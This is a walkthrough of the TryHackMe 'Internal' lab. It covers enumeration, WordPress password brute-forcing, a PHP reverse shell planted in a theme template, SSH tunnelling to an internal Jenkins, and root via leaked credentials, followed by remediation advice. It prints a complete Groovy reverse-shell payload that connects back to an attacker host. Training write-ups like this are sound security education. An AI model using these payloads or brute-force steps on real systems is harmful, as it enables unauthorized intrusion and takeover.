

TryHackMe: Internal — Penetration Testing Walkthrough




📋 Executive Summary

Internal is a hard-difficulty penetration testing challenge on TryHackMe designed to simulate a real-world corporate assessment. The engagement involves external reconnaissance, web application enumeration, exploiting a vulnerable WordPress instance, horizontal privilege escalation via plaintext credentials, internal network pivoting via SSH port forwarding, and vertical privilege escalation through an internal Jenkins Docker container to achieve full root compromise.

🛠️ Tools & Techniques Used

• Reconnaissance & Scanning: Nmap, Gobuster
• CMS Enumeration & Exploitation: WPScan, PHP Reverse Shell
• Pivoting & Tunneling: SSH Local Port Forwarding
• Brute-Forcing: Hydra / Burp Suite Intruder
• Post-Exploitation: LinPEAS, Groovy Script Console

🔍 Phase 1: Reconnaissance & Enumeration


1.1 Host Configuration

Added the target IP address to /etc/hosts for easier domain resolution:
bash
echo "<TARGET_IP> internal.thm" | sudo tee -a /etc/hosts
সতর্ক হয়ে কোড ব্যবহার করুন।

1.2 Nmap Scan

Performed a comprehensive TCP port scan to identify exposed services and versions:
bash
nmap -sC -sV -oN nmap_scan.txt internal.thm
সতর্ক হয়ে কোড ব্যবহার করুন।
Key Findings:

Port	State	Service	Version
22/tcp
	Open	SSH	OpenSSH 7.6p1 Ubuntu
80/tcp
	Open	HTTP	Apache httpd 2.4.29

(Add screenshot: ![Nmap Scan](PoC/01_nmap.png))

1.3 Directory Enumeration

Navigating to http://internal.thm revealed the default Apache2 Ubuntu page. Running gobuster uncovered hidden directories:
bash
gobuster dir -u http://internal.thm -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o gobuster.txt
সতর্ক হয়ে কোড ব্যবহার করুন।
Discovered Directories:
• /blog (WordPress Installation)
• /phpmyadmin (Database Management Interface)

🌐 Phase 2: Web Exploitation (WordPress)


2.1 User Enumeration & Brute-Force

Using WPScan against /blog identified a valid username (admin):
bash
wpscan --url http://internal.thm/blog --enumerate u
সতর্ক হয়ে কোড ব্যবহার করুন।
With the username confirmed, a password brute-force attack was executed using rockyou.txt:
bash
wpscan --url http://internal.thm/blog -U admin -P /usr/share/wordlists/rockyou.txt
সতর্ক হয়ে কোড ব্যবহার করুন।
• Credentials Discovered: admin : <REDACTED_PASSWORD>
(Add screenshot: ![WPScan Brute Force](PoC/02_wpscan.png))

2.2 Foothold (www-data)

1. Logged into the WordPress admin dashboard at http://internal.thm/blog/wp-admin.
2. Navigated to Appearance > Theme Editor and selected the 404.php template under the active theme.
3. Replaced the template contents with a standard PentestMonkey PHP Reverse Shell configured with the attacker IP and listening port.
4. Started a Netcat listener (nc -lvnp 4444) and triggered the payload by visiting http://internal.thm/blog/wp-content/themes/twentyseventeen/404.php.
Result: Obtained an interactive shell as www-data.

📈 Phase 3: Horizontal Privilege Escalation (user.txt)


3.1 Local Enumeration

While enumerating sensitive system directories (/opt, /var/www, /home), an interesting file was discovered in /opt:
bash
cat /opt/wp-save.txt
সতর্ক হয়ে কোড ব্যবহার করুন।
The file contained plaintext SSH credentials for a local user named aubreanna:
• Username: aubreanna
• Password: <REDACTED_PASSWORD>

3.2 User Access

Connected via SSH using the discovered credentials:
bash
ssh aubreanna@internal.thm
সতর্ক হয়ে কোড ব্যবহার করুন।
Navigated to /home/aubreanna and retrieved the first flag:
bash
cat user.txt
সতর্ক হয়ে কোড ব্যবহার করুন।
(Add screenshot: ![User Flag](PoC/03_user_flag.png))

🔀 Phase 4: Pivoting & Vertical Privilege Escalation (root.txt)


4.1 Internal Service Discovery

Further enumeration inside aubreanna's home directory revealed jenkins.txt, indicating an internal Jenkins instance running on a Docker container at 172.17.0.2:8080.

4.2 SSH Local Port Forwarding

To access the internal Jenkins web interface from the attacker machine, an SSH tunnel was established:
bash
ssh -L 8080:172.17.0.2:8080 aubreanna@internal.thm
সতর্ক হয়ে কোড ব্যবহার করুন।
The Jenkins login portal was now accessible via http://localhost:8080.

4.3 Jenkins Exploitation

1. Brute-forced the admin account on the Jenkins login page using Hydra with rockyou.txt.
2. Logged into the Jenkins dashboard and navigated to Manage Jenkins > Script Console.
3. Executed a Groovy reverse shell payload to gain access to the underlying Docker container:
groovy
String host="<ATTACKER_IP>";
int port=5555;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
সতর্ক হয়ে কোড ব্যবহার করুন।

4.4 Root Compromise

Inside the Jenkins container, enumerating /opt revealed another credential file (/opt/note.txt) containing the host's root password.
Switched to the root user on the main host machine via SSH:
bash
ssh root@internal.thm
cat /root/root.txt
সতর্ক হয়ে কোড ব্যবহার করুন।
(Add screenshot: ![Root Flag](PoC/04_root_flag.png))

🛡️ Remediation & Security Recommendations

1. Enforce Strong Password Policies: Replace weak administrative passwords on both WordPress and Jenkins with complex, unique credentials and enable Multi-Factor Authentication (MFA).
2. Disable Theme/Plugin File Editing: Set define('DISALLOW_FILE_EDIT', true); inside wp-config.php to prevent remote code execution via the WordPress dashboard.
3. Eliminate Plaintext Credentials: Remove sensitive credential backups (/opt/wp-save.txt and /opt/note.txt) from the filesystem and utilize secure secrets management.
4. Restrict Internal Network Access: Implement strict firewall rules and network segmentation to limit unauthorized container-to-host lateral movement.

⚠️ Disclaimer
